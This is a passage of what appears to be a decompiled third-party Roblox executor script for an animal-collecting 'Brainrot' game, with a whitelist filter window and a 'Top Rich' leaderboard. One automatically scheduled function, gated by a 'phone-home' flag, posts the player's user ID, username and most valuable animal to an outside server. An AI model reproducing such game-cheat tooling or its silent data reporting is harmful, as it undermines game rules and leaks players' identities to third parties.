		ScrollingFrame.Name = "ResultsScrollingFrame"
		ScrollingFrame.Size = UDim2.new(1, -10, 1, -130)
		ScrollingFrame.Position = UDim2.new(0, 5, 0, 115)
		ScrollingFrame.BackgroundTransparency = 1
		ScrollingFrame.BorderSizePixel = 0
		ScrollingFrame.ScrollBarThickness = 3
		ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
		ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
		ScrollingFrame.ZIndex = 10
		ScrollingFrame.Parent = t1.parent13

		local UIListLayout = Instance.new("UIListLayout")

		UIListLayout.Padding = UDim.new(0, 6)
		UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
		UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
		UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout.Parent = ScrollingFrame

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingTop = UDim.new(0, 5)
		UIPadding.PaddingLeft = UDim.new(0, 2)
		UIPadding.PaddingRight = UDim.new(0, 2)
		UIPadding.Parent = ScrollingFrame

		local function v1250()
			for _, child in ipairs(ScrollingFrame:GetChildren()) do
				if child:IsA("Frame") and child.Name ~= "MainLayout" and child.Name ~= "FramePadding" then
					child:Destroy()
				end
			end
		end
		local function createFrame(p196, p197, p198)
			local Frame2 = Instance.new("Frame")

			Frame2.Name = "AnimalCard_" .. p196.name
			Frame2.Size = UDim2.new(1, 0, 0, 75)
			Frame2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame2.BackgroundTransparency = 0.2
			Frame2.BorderSizePixel = 0
			Frame2.LayoutOrder = p198
			Frame2.ZIndex = 2000
			Frame2.Parent = ScrollingFrame

			local UICorner7 = Instance.new("UICorner")

			UICorner7.CornerRadius = UDim.new(0, 8)
			UICorner7.Parent = Frame2

			local Frame3 = Instance.new("Frame")

			Frame3.Name = "InfoContainer"
			Frame3.Size = UDim2.new(1, -10, 1, -10)
			Frame3.Position = UDim2.new(0, 5, 0, 5)
			Frame3.BackgroundTransparency = 1
			Frame3.ZIndex = 5600
			Frame3.Parent = Frame2

			local UIListLayout2 = Instance.new("UIListLayout")

			UIListLayout2.FillDirection = Enum.FillDirection.Horizontal
			UIListLayout2.HorizontalAlignment = Enum.HorizontalAlignment.Left
			UIListLayout2.VerticalAlignment = Enum.VerticalAlignment.Center
			UIListLayout2.Padding = UDim.new(0, 10)
			UIListLayout2.SortOrder = Enum.SortOrder.LayoutOrder
			UIListLayout2.Parent = Frame3

			local Frame4 = Instance.new("Frame")

			Frame4.Size = UDim2.new(0, 60, 1, 0)
			Frame4.BackgroundTransparency = 1
			Frame4.LayoutOrder = 1
			Frame4.ZIndex = 5600
			Frame4.Parent = Frame3

			local ViewportFrame = Instance.new("ViewportFrame")

			ViewportFrame.Size = UDim2.new(1, 0, 1, 0)
			ViewportFrame.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
			ViewportFrame.BorderSizePixel = 1
			ViewportFrame.BorderColor3 = Color3.fromRGB(60, 60, 60)
			ViewportFrame.ZIndex = 5700
			ViewportFrame.Parent = Frame4

			local UICorner8 = Instance.new("UICorner")

			UICorner8.CornerRadius = UDim.new(0, 6)
			UICorner8.Parent = ViewportFrame

			local Camera = Instance.new("Camera")

			Camera.FieldOfView = 45
			ViewportFrame.CurrentCamera = Camera
			Camera.Parent = ViewportFrame

			local WorldModel = Instance.new("WorldModel")

			WorldModel.Parent = ViewportFrame
			task.spawn(function()
				if p196.model then
					local clone = p196.model:Clone()

					clone.Parent = WorldModel

					if not clone.PrimaryPart then
						local RootPart = clone:FindFirstChild("RootPart", true)

						if RootPart and RootPart:IsA("BasePart") then
							clone.PrimaryPart = RootPart
						end
					end

					if clone.PrimaryPart then
						clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(160), 0))

						local _, v1266 = clone:GetBoundingBox()

						Camera.CFrame = CFrame.new(Vector3.new(0, v1266.Y / 2, math.max(v1266.X, v1266.Y, v1266.Z) * 1.6), Vector3.new(0, v1266.Y / 2, 0))
					end
				end
			end)

			local Frame5 = Instance.new("Frame")

			Frame5.Name = "TextInfoContainer"
			Frame5.Size = UDim2.new(0.5, 0, 1, 0)
			Frame5.BackgroundTransparency = 1
			Frame5.LayoutOrder = 2
			Frame5.ZIndex = 5600
			Frame5.Parent = Frame3

			local UIListLayout3 = Instance.new("UIListLayout")

			UIListLayout3.Padding = UDim.new(0, 4)
			UIListLayout3.HorizontalAlignment = Enum.HorizontalAlignment.Left
			UIListLayout3.VerticalAlignment = Enum.VerticalAlignment.Center
			UIListLayout3.SortOrder = Enum.SortOrder.LayoutOrder
			UIListLayout3.Parent = Frame5

			local TextLabel2 = Instance.new("TextLabel")

			TextLabel2.Name = "NameLabel"
			TextLabel2.Size = UDim2.new(1, 0, 0, 25)
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Text = p196.name
			TextLabel2.TextColor3 = p197 and Color3.fromRGB(40, 200, 255) or Color3.fromRGB(0, 220, 255)
			TextLabel2.TextSize = 12
			TextLabel2.Font = Enum.Font.GothamBold
			TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel2.TextTruncate = Enum.TextTruncate.AtEnd
			TextLabel2.LayoutOrder = 1
			TextLabel2.ZIndex = 2000
			TextLabel2.Parent = Frame5

			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Name = "StatusLabel"
			TextLabel3.Size = UDim2.new(1, 0, 0, 18)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Text = p197 and "✅ In Whitelist" or "❌ Not in Whitelist"
			TextLabel3.TextColor3 = p197 and Color3.fromRGB(40, 167, 69) or Color3.fromRGB(150, 150, 150)
			TextLabel3.TextSize = 10
			TextLabel3.Font = Enum.Font.Gotham
			TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel3.LayoutOrder = 2
			TextLabel3.ZIndex = 5600
			TextLabel3.Parent = Frame5

			local Frame6 = Instance.new("Frame")

			Frame6.Size = UDim2.new(0, 65, 1, 0)
			Frame6.BackgroundTransparency = 1
			Frame6.LayoutOrder = 3
			Frame6.ZIndex = 5600
			Frame6.Parent = Frame3

			local TextButton4 = Instance.new("TextButton")

			TextButton4.Size = UDim2.new(1, 0, 0.5, 0)
			TextButton4.Position = UDim2.new(0, 0, 0.25, 0)
			TextButton4.Text = p197 and "Remove" or "Add"
			TextButton4.TextColor3 = Color3.new(1, 1, 1)
			TextButton4.TextSize = 11
			TextButton4.Font = Enum.Font.GothamBold
			TextButton4.BackgroundColor3 = p197 and Color3.fromRGB(220, 53, 69) or Color3.fromRGB(40, 167, 69)
			TextButton4.BorderSizePixel = 0
			TextButton4.ZIndex = 5700
			TextButton4.Parent = Frame6

			local UICorner9 = Instance.new("UICorner")

			UICorner9.CornerRadius = UDim.new(0, 6)
			UICorner9.Parent = TextButton4
			TextButton4.MouseEnter:Connect(function()
				TweenService:Create(TextButton4, TweenInfo.new(0.2), {
					BackgroundColor3 = p197 and Color3.fromRGB(240, 70, 85) or Color3.fromRGB(50, 200, 80)
				}):Play()
			end)
			TextButton4.MouseLeave:Connect(function()
				TweenService:Create(TextButton4, TweenInfo.new(0.2), {
					BackgroundColor3 = p197 and Color3.fromRGB(220, 53, 69) or Color3.fromRGB(40, 167, 69)
				}):Play()
			end)
			TextButton4.MouseButton1Click:Connect(function()
				if p197 then
					local whitelist = {}

					for _, v in ipairs(filterData.whitelist) do
						if string.lower(v) ~= string.lower(p196.name) then
							table.insert(whitelist, v)
						end
					end

					filterData.whitelist = whitelist
					t1.saveFilterWhitelist()
					showNotification("🗑️ Removed", string.format("%s removed from whitelist", p196.name), 2)
					displaySearchResults(TextBox.Text)
				else
					table.insert(filterData.whitelist, p196.name)
					t1.saveFilterWhitelist()
					showNotification("➕ Added", string.format("%s added to whitelist", p196.name), 2)
					displaySearchResults(TextBox.Text)
				end

				if TextButton2 then
					TextButton2.Text = filterData.enabled and "✓ Filter ON" or "✗ Filter OFF"
				end
			end)

			return Frame2
		end

		getAllAnimalNames = function()
			local t59 = {}

			if not t1.BrainrotSizes then
				warn("⚠️ BrainrotSizes no encontrado")

				return t59
			end

			for _, child in ipairs(t1.BrainrotSizes:GetChildren()) do
				table.insert(t59, child.Name)
			end

			return t59
		end
		displaySearchResults = function(p199)
			local v1280 = string.gsub(p199, "^%s*(.-)%s*$", "%1")

			v1250()

			local EmptyMessage = ScrollingFrame:FindFirstChild("EmptyMessage")

			if EmptyMessage then
				EmptyMessage:Destroy()
			end

			if #v1280 < 3 then
				if #filterData.whitelist ~= 0 then
					local t60 = {}

					for _, v in ipairs(filterData.whitelist) do
						local v1285 = t1.BrainrotAssets.getModel(v)

						if v1285 then
							table.insert(t60, {
								name = v,
								model = v1285
							})
						end
					end

					table.sort(t60, function(p200, p201)
						return string.lower(p200.name) < string.lower(p201.name)
					end)

					local Frame2 = Instance.new("Frame")

					Frame2.Name = "WhitelistTitle"
					Frame2.Size = UDim2.new(1, 0, 0, 30)
					Frame2.BackgroundTransparency = 1
					Frame2.LayoutOrder = 1
					Frame2.Parent = ScrollingFrame

					local n15 = 2
					local n16 = 30
					local TextLabel2 = Instance.new("TextLabel")

					TextLabel2.Size = UDim2.new(1, 0, 1, 0)
					TextLabel2.BackgroundTransparency = 1
					TextLabel2.Text = "📋 MY WHITELIST (" .. #t60 .. " animals)"
					TextLabel2.TextColor3 = Color3.fromRGB(100, 200, 255)
					TextLabel2.TextSize = 12
					TextLabel2.Font = Enum.Font.GothamBold
					TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
					TextLabel2.Parent = Frame2

					local Frame3 = Instance.new("Frame")

					Frame3.Size = UDim2.new(1, -20, 0, 1)
					Frame3.Position = UDim2.new(0, 10, 1, -5)
					Frame3.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
					Frame3.BorderSizePixel = 0
					Frame3.Parent = Frame2

					for _, v in ipairs(t60) do
						createFrame(v, true, n15)
						n15 += 1
						n16 = n16 + 75 + 6
					end

					ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, n16 + 10)

					return
				end

				local TextLabel2 = Instance.new("TextLabel")

				TextLabel2.Name = "EmptyMessage"
				TextLabel2.Size = UDim2.new(1, 0, 0, 40)
				TextLabel2.Position = UDim2.new(0, 0, 0.5, -20)
				TextLabel2.AnchorPoint = Vector2.new(0, 0.5)
				TextLabel2.BackgroundTransparency = 1
				TextLabel2.Text = "📋 No animals in whitelist yet.\n🔍 Type at least 3 letters to search..."
				TextLabel2.TextColor3 = Color3.fromRGB(150, 150, 150)
				TextLabel2.TextSize = 11
				TextLabel2.Font = Enum.Font.Gotham
				TextLabel2.TextWrapped = true
				TextLabel2.ZIndex = 5000
				TextLabel2.Parent = ScrollingFrame
				ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 60)

				return
			end

			local v1294 = t1.findAnimalSearchMatches(v1280)

			if #v1294 == 0 then
				local TextLabel2 = Instance.new("TextLabel")

				TextLabel2.Name = "EmptyMessage"
				TextLabel2.Size = UDim2.new(1, 0, 0, 40)
				TextLabel2.Position = UDim2.new(0, 0, 0.5, -20)
				TextLabel2.AnchorPoint = Vector2.new(0, 0.5)
				TextLabel2.BackgroundTransparency = 1
				TextLabel2.Text = "❌ No animals found for: " .. v1280
				TextLabel2.TextColor3 = Color3.fromRGB(255, 100, 100)
				TextLabel2.TextSize = 12
				TextLabel2.Font = Enum.Font.Gotham
				TextLabel2.TextWrapped = true
				TextLabel2.ZIndex = 5000
				TextLabel2.Parent = ScrollingFrame
				ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 50)

				return
			end

			local t61 = {}
			local t62 = {}

			for _, v in ipairs(v1294) do
				local v1300 = false

				for _, v2 in ipairs(filterData.whitelist) do
					if string.lower(v2) == string.lower(v.name) then
						v1300 = true

						break
					end
				end

				if v1300 then
					table.insert(t61, v)
				else
					table.insert(t62, v)
				end
			end

			table.sort(t61, function(p202, p203)
				return string.lower(p202.name) < string.lower(p203.name)
			end)
			table.sort(t62, function(p204, p205)
				return string.lower(p204.name) < string.lower(p205.name)
			end)

			local n17 = 0
			local layoutOrder = 1

			local function createFrame2(p206, p207)
				local Frame2 = Instance.new("Frame")

				Frame2.Name = "Separator_" .. p206
				Frame2.Size = UDim2.new(1, 0, 0, 25)
				Frame2.BackgroundTransparency = 1
				Frame2.LayoutOrder = p207
				Frame2.Parent = ScrollingFrame

				local Frame3 = Instance.new("Frame")

				Frame3.Size = UDim2.new(0.9, 0, 0, 1)
				Frame3.Position = UDim2.new(0.05, 0, 0.5, 0)
				Frame3.BackgroundColor3 = Color3.fromRGB(80, 80, 80)
				Frame3.BorderSizePixel = 0
				Frame3.Parent = Frame2

				local TextLabel2 = Instance.new("TextLabel")

				TextLabel2.Size = UDim2.new(0, 0, 1, 0)
				TextLabel2.Position = UDim2.new(0.5, 0, 0, 0)
				TextLabel2.AnchorPoint = Vector2.new(0.5, 0)
				TextLabel2.BackgroundTransparency = 1
				TextLabel2.Text = p206
				TextLabel2.TextColor3 = Color3.fromRGB(200, 200, 200)
				TextLabel2.TextSize = 10
				TextLabel2.Font = Enum.Font.GothamBold
				TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
				TextLabel2.AutomaticSize = Enum.AutomaticSize.X
				TextLabel2.Parent = Frame2
				TextLabel2.Position = UDim2.new(0.5, -TextLabel2.TextBounds.X / 2, 0, -8)

				return Frame2
			end

			if #t61 > 0 then
				createFrame2("📋 IN WHITELIST (" .. #t61 .. ")", layoutOrder)
				layoutOrder += 1
				n17 += 25

				for _, v in ipairs(t61) do
					createFrame(v, true, layoutOrder)
					layoutOrder += 1
					n17 = n17 + 75 + 6
				end

				if #t62 > 0 then
					local Frame2 = Instance.new("Frame")

					Frame2.Name = "Spacer"
					Frame2.Size = UDim2.new(1, 0, 0, 10)
					Frame2.BackgroundTransparency = 1
					Frame2.LayoutOrder = layoutOrder
					Frame2.Parent = ScrollingFrame
					layoutOrder += 1
					n17 += 10
				end
			end

			if #t62 > 0 then
				createFrame2("🔍 OTHER RESULTS (" .. #t62 .. ")", layoutOrder)

				local v1312 = layoutOrder + 1

				n17 += 25

				for _, v in ipairs(t62) do
					createFrame(v, false, v1312)
					v1312 += 1
					n17 = n17 + 75 + 6
				end
			end

			ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, n17 + 10)
		end

		local n18 = 0

		TextBox.Changed:Connect(function(p208)
			if p208 == "Text" then
				n18 = tick()
				task.delay(0.3, function()
					if tick() - n18 >= 0.29 then
						displaySearchResults(TextBox.Text)
					end
				end)
			end
		end)
		task.spawn(function()
			task.wait(0.1)
			displaySearchResults("")
		end)
		TextButton2.MouseButton1Click:Connect(function()
			filterData.enabled = not filterData.enabled
			TextButton2.Text = filterData.enabled and "✓ Filter ON" or "✗ Filter OFF"
			TextButton2.TextColor3 = filterData.enabled and Color3.fromRGB(40, 167, 69) or Color3.fromRGB(220, 53, 69)
			showNotification(filterData.enabled and "✅ Filter Enabled" or "❌ Filter Disabled", filterData.enabled and "Showing only whitelisted animals" or "Showing all animals", 2)
		end)
		TextButton3.MouseButton1Click:Connect(function()
			filterData.whitelist = {}
			t1.saveFilterWhitelist()
			showNotification("🗑️ Whitelist Cleared", "All animals removed from whitelist", 3)

			if #TextBox.Text >= 3 then
				displaySearchResults(TextBox.Text)
			end
		end)

		local u1316 = false
		local Position
		local Position2

		TextLabel.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 then
				u1316 = true
				Position = input.Position
				Position2 = t1.parent13.Position

				local connection = UserInputService.InputChanged:Connect(function(input2)
					if u1316 and input2.UserInputType == Enum.UserInputType.MouseMovement then
						local v1320 = input2.Position - Position

						t1.parent13.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1320.X, Position2.Y.Scale, Position2.Y.Offset + v1320.Y)
					end
				end)
				local connection2

				connection2 = UserInputService.InputEnded:Connect(function(input2)
					if input2.UserInputType == Enum.UserInputType.MouseButton1 then
						u1316 = false
						connection:Disconnect()
						connection2:Disconnect()
					end
				end)
			end
		end)
		t1.parent13.Destroying:Connect(function()
			t1.isItemSelectionOpen = false
			t1.parent13 = nil
		end)
	end
end

t1.isEnabled19 = false
t1.isEnabled20 = false
topRichList = {}
t1.publishWealthLeaderboardEntry = function(p209)
	if not p209 then
		return false
	end

	if t1._blockOptionalPhoneHome ~= false then
		return false
	end

	local t63 = {
		userId = LocalPlayer.UserId,
		username = LocalPlayer.Name,
		animalName = p209.name,
		animalDisplayName = p209.displayName,
		animalValue = t1.NumberUtils:ToString(p209.value),
		animalValueRaw = p209.value,
		animalRarity = p209.rarity,
		animalMutation = p209.mutation,
		animalTraits = p209.traits
	}
	local ok, result = pcall(function()
		return request({
			Url = TOP_RICH_URL,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json"
			},
			Body = HttpService:JSONEncode(t63)
		})
	end)

	if not ok or not result or result.StatusCode ~= 200 then
		return false
	end

	local ok2, result2 = pcall(function()
		return HttpService:JSONDecode(result.Body)
	end)

	if ok2 and result2 and result2.rank then
		showNotification("👑 Top Rich", string.format("Rank #%d | Value: %s", result2.rank, t1.NumberUtils:ToString(p209.value)), 4)
	end

	return true
end
getTopRichFromAPI = function()
	local ok, result = pcall(function()
		return request({
			Url = TOP_RICH_URL,
			Method = "GET",
			Headers = {
				["Content-Type"] = "application/json",
				["Cache-Control"] = "no-cache"
			}
		})
	end)

	if ok then
		if result and result.StatusCode == 200 then
			local ok2, result2 = pcall(function()
				return HttpService:JSONDecode(result.Body)
			end)

			if ok2 and result2 then
				return result2
			end
		end
	end

	return {}
end
task.spawn(function()
	task.wait(5)

	if t1.isEnabled19 or t1.isEnabled20 then
		return
	end

	t1.isEnabled20 = true

	local v1331 = getMostValuableAnimal()

	if v1331 then
		t1.publishWealthLeaderboardEntry(v1331)
		t1.isEnabled19 = true
	end

	t1.isEnabled20 = false
end)

do
	openTopRichWindow = function()
		if t1.isLeaderboardOpen and t1.parent14 then
			t1.parent14:Destroy()
			t1.parent14 = nil
			t1.isLeaderboardOpen = false

			return
		end

		if t1.isMainMenuOpen then
			t1.isMainMenuOpen = false
			t1.parent16.Visible = false
		end

		if t1.isPvpFinderOpen and t1.parent11 then
			t1.parent11:Destroy()
			t1.parent11 = nil
			t1.isPvpFinderOpen = false
		end

		if t1.isTradeFinderOpen and t1.parent12 then
			t1.parent12:Destroy()
			t1.parent12 = nil
			t1.isTradeFinderOpen = false
		end

		if t1.isItemSelectionOpen and t1.parent13 then
			t1.parent13:Destroy()
			t1.parent13 = nil
			t1.isItemSelectionOpen = false
		end

		t1.isLeaderboardOpen = true
		t1.parent14 = Instance.new("Frame")
		t1.parent14.Size = UDim2.new(0, 280, 0, 320)
		t1.parent14.Position = UDim2.new(0.5, -140, 0.5, -160)
		t1.parent14.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
		t1.parent14.BackgroundTransparency = 0.15
		t1.parent14.BorderSizePixel = 0
		t1.parent14.ZIndex = 1000
		t1.parent14.Parent = t1.zlChat

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 10)
		UICorner.Parent = t1.parent14

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(1, 0, 0, 35)
		TextLabel.Position = UDim2.new(0, 0, 0, 0)
		TextLabel.Text = "👑 TOP RICH 👑"
		TextLabel.TextColor3 = Color3.fromRGB(0, 220, 255)
		TextLabel.TextSize = 14
		TextLabel.Font = Enum.Font.GothamBold
		TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
		TextLabel.BackgroundTransparency = 0.1
		TextLabel.BorderSizePixel = 0
		TextLabel.ZIndex = 1001
		TextLabel.Parent = t1.parent14

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 10)
		UICorner2.Parent = TextLabel

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0, 25, 0, 25)
		TextButton.Position = UDim2.new(1, -30, 0, 5)
		TextButton.Text = "X"
		TextButton.TextColor3 = Color3.new(1, 1, 1)
		TextButton.TextSize = 12
		TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
		TextButton.BorderSizePixel = 0
		TextButton.ZIndex = 1002
		TextButton.Parent = t1.parent14

		local UICorner3 = Instance.new("UICorner")

		UICorner3.CornerRadius = UDim.new(0, 5)
		UICorner3.Parent = TextButton
		TextButton.MouseButton1Click:Connect(function()
			if t1.parent14 then
				t1.parent14:Destroy()
				t1.parent14 = nil
				t1.isLeaderboardOpen = false
			end
		end)

		local ScrollingFrame = Instance.new("ScrollingFrame")

		ScrollingFrame.Name = "TopRichScrollingFrame"
		ScrollingFrame.Size = UDim2.new(1, -10, 1, -50)
		ScrollingFrame.Position = UDim2.new(0, 5, 0, 45)
		ScrollingFrame.BackgroundTransparency = 1
		ScrollingFrame.BorderSizePixel = 0
		ScrollingFrame.ScrollBarThickness = 3
		ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
		ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
		ScrollingFrame.ZIndex = 1000
		ScrollingFrame.Parent = t1.parent14

		local UIListLayout = Instance.new("UIListLayout")

		UIListLayout.Padding = UDim.new(0, 5)
		UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
		UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
		UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
		UIListLayout.Parent = ScrollingFrame

		local UIPadding = Instance.new("UIPadding")

		UIPadding.PaddingTop = UDim.new(0, 5)
		UIPadding.PaddingLeft = UDim.new(0, 2)
		UIPadding.PaddingRight = UDim.new(0, 2)
		UIPadding.Parent = ScrollingFrame

		local function v1340(p210)
			if p210 == 1 then
				return Color3.fromRGB(0, 220, 255)
			end

			if p210 == 2 then
				return Color3.fromRGB(192, 192, 192)
			end

			if p210 == 3 then
				return Color3.fromRGB(45, 105, 145)
			end

			return Color3.fromRGB(100, 150, 255)
		end
		local function v1341(p211)
			if p211 and not (#p211 <= 4) then
				return string.sub(p211, 1, #p211 - 3) .. "..."
			end

			return p211 or "???"
		end
		local function createFrame(p212, p213, p214)
			local Frame = Instance.new("Frame")

			Frame.Name = "TopRichCard_" .. p213
			Frame.Size = UDim2.new(1, 0, 0, 70)
			Frame.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
			Frame.BackgroundTransparency = 0.2
			Frame.BorderSizePixel = 0
			Frame.LayoutOrder = p214
			Frame.Parent = ScrollingFrame

			local UICorner4 = Instance.new("UICorner")

			UICorner4.CornerRadius = UDim.new(0, 6)
			UICorner4.Parent = Frame

			local Frame2 = Instance.new("Frame")

			Frame2.Size = UDim2.new(1, -8, 1, -6)
			Frame2.Position = UDim2.new(0, 4, 0, 3)
			Frame2.BackgroundTransparency = 1
			Frame2.Parent = Frame

			local UIListLayout2 = Instance.new("UIListLayout")

			UIListLayout2.FillDirection = Enum.FillDirection.Horizontal
			UIListLayout2.HorizontalAlignment = Enum.HorizontalAlignment.Left
			UIListLayout2.VerticalAlignment = Enum.VerticalAlignment.Center
			UIListLayout2.Padding = UDim.new(0, 5)
			UIListLayout2.SortOrder = Enum.SortOrder.LayoutOrder
			UIListLayout2.Parent = Frame2

			local Frame3 = Instance.new("Frame")

			Frame3.Size = UDim2.new(0, 30, 1, 0)
			Frame3.BackgroundTransparency = 1
			Frame3.LayoutOrder = 1
			Frame3.ZIndex = 2000
			Frame3.Parent = Frame2

			local TextLabel2 = Instance.new("TextLabel")

			TextLabel2.Size = UDim2.new(1, 0, 1, 0)
			TextLabel2.BackgroundTransparency = 1
			TextLabel2.Text = "#" .. p213
			TextLabel2.TextColor3 = v1340(p213)
			TextLabel2.TextSize = 16
			TextLabel2.ZIndex = 2002
			TextLabel2.Font = Enum.Font.GothamBold
			TextLabel2.TextXAlignment = Enum.TextXAlignment.Center
			TextLabel2.Parent = Frame3

			local Frame4 = Instance.new("Frame")

			Frame4.Size = UDim2.new(0, 45, 1, 0)
			Frame4.BackgroundTransparency = 1
			Frame4.LayoutOrder = 2
			Frame4.ZIndex = 1000
			Frame4.Parent = Frame2

			local ImageLabel = Instance.new("ImageLabel")

			ImageLabel.Size = UDim2.new(1, 0, 1, 0)
			ImageLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
			ImageLabel.BackgroundTransparency = 1
			ImageLabel.BorderSizePixel = 1
			ImageLabel.ZIndex = 2004
			ImageLabel.BorderColor3 = Color3.fromRGB(80, 80, 80)
			ImageLabel.ScaleType = Enum.ScaleType.Fit
			ImageLabel.Parent = Frame4
			ImageLabel.Image = "rbxthumb://type=AvatarHeadShot&id=" .. (p212.userId or 0) .. "&w=150&h=150"

			local UICorner5 = Instance.new("UICorner")

			UICorner5.CornerRadius = UDim.new(0, 6)
			UICorner5.Parent = ImageLabel
			pcall(function()
				ImageLabel.Error:Connect(function()
					ImageLabel.Image = "rbxassetid://6031094971"
				end)
			end)

			local Frame5 = Instance.new("Frame")

			Frame5.Size = UDim2.new(0, 50, 0.85, 0)
			Frame5.Position = UDim2.new(0, 0, 0.5, 0)
			Frame5.AnchorPoint = Vector2.new(0, 0.5)
			Frame5.BackgroundTransparency = 1
			Frame5.LayoutOrder = 3
			Frame5.Parent = Frame2

			local ViewportFrame = Instance.new("ViewportFrame")

			ViewportFrame.Size = UDim2.new(1, 0, 1, 0)
			ViewportFrame.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
			ViewportFrame.BorderSizePixel = 1
			ViewportFrame.ZIndex = 1000
			ViewportFrame.BorderColor3 = Color3.fromRGB(80, 80, 80)
			ViewportFrame.Parent = Frame5

			local UICorner6 = Instance.new("UICorner")

			UICorner6.CornerRadius = UDim.new(0, 6)
			UICorner6.Parent = ViewportFrame

			local Camera = Instance.new("Camera")

			Camera.FieldOfView = 45
			ViewportFrame.CurrentCamera = Camera
			Camera.Parent = ViewportFrame

			local WorldModel = Instance.new("WorldModel")

			WorldModel.Parent = ViewportFrame
			task.spawn(function()
				local v1357 = t1.ReplicatedStorage3:WaitForChild("Models"):WaitForChild("Animals"):FindFirstChild(p212.animalName)

				if v1357 then
					local clone = v1357:Clone()

					clone.Parent = WorldModel

					if not clone.PrimaryPart then
						local RootPart = clone:FindFirstChild("RootPart", true)

						if RootPart and RootPart:IsA("BasePart") then
							clone.PrimaryPart = RootPart
						end
					end

					if clone.PrimaryPart then
						clone:PivotTo(CFrame.new(0, 0, 0) * CFrame.Angles(0, math.rad(160), 0))

						local _, v1361 = clone:GetBoundingBox()

						Camera.CFrame = CFrame.new(Vector3.new(0, v1361.Y / 2, math.max(v1361.X, v1361.Y, v1361.Z) * 1.6), Vector3.new(0, v1361.Y / 2, 0))

						local v1362 = t1.ReplicatedStorage3:WaitForChild("Animations"):WaitForChild("Animals"):FindFirstChild(p212.animalName)

						if v1362 then
							local Walk = v1362:FindFirstChild("Walk")

							if Walk then
								local AnimationController = clone:FindFirstChildOfClass("AnimationController")

								if AnimationController then
									local Animator = AnimationController:FindFirstChildOfClass("Animator")

									if not Animator then
										Animator = Instance.new("Animator")
										Animator.Parent = AnimationController
									end

									local v1366 = Animator:LoadAnimation(Walk)

									v1366.Looped = true
									v1366:Play()
								end
							end
						end
					end
				end
			end)

			local Frame6 = Instance.new("Frame")

			Frame6.Size = UDim2.new(0, 115, 1, 0)
			Frame6.BackgroundTransparency = 1
			Frame6.LayoutOrder = 4
			Frame6.ZIndex = 1000
			Frame6.Parent = Frame2

			local UIListLayout3 = Instance.new("UIListLayout")

			UIListLayout3.Padding = UDim.new(0, 2)
			UIListLayout3.HorizontalAlignment = Enum.HorizontalAlignment.Left
			UIListLayout3.VerticalAlignment = Enum.VerticalAlignment.Center
			UIListLayout3.SortOrder = Enum.SortOrder.LayoutOrder
			UIListLayout3.Parent = Frame6

			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Size = UDim2.new(1, 0, 0, 20)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Text = v1341(p212.username or "Unknown")
			TextLabel3.TextColor3 = Color3.fromRGB(0, 220, 255)
			TextLabel3.TextSize = 10
			TextLabel3.Font = Enum.Font.GothamBold
			TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel3.TextTruncate = Enum.TextTruncate.AtEnd
			TextLabel3.LayoutOrder = 1
			TextLabel3.ZIndex = 2002
			TextLabel3.Parent = Frame6

			local TextLabel4 = Instance.new("TextLabel")

			TextLabel4.Size = UDim2.new(1, 0, 0, 16)
			TextLabel4.BackgroundTransparency = 1

			local animalDisplayName = p212.animalDisplayName or p212.animalName

			if #animalDisplayName > 12 then
				animalDisplayName = string.sub(animalDisplayName, 1, 10) .. ".."
			end

			TextLabel4.Text = "🐾 " .. animalDisplayName
			TextLabel4.TextColor3 = Color3.fromRGB(100, 200, 100)
			TextLabel4.TextSize = 9
			TextLabel4.Font = Enum.Font.GothamMedium
			TextLabel4.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel4.TextTruncate = Enum.TextTruncate.AtEnd
			TextLabel4.LayoutOrder = 2
			TextLabel4.ZIndex = 1000
			TextLabel4.Parent = Frame6

			local TextLabel5 = Instance.new("TextLabel")

			TextLabel5.Size = UDim2.new(1, 0, 0, 16)
			TextLabel5.BackgroundTransparency = 1
			TextLabel5.Text = "💰 " .. (p212.animalValue or "$0/s")
			TextLabel5.TextColor3 = Color3.fromRGB(255, 200, 100)
			TextLabel5.TextSize = 9
			TextLabel5.Font = Enum.Font.GothamBold
			TextLabel5.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel5.LayoutOrder = 3
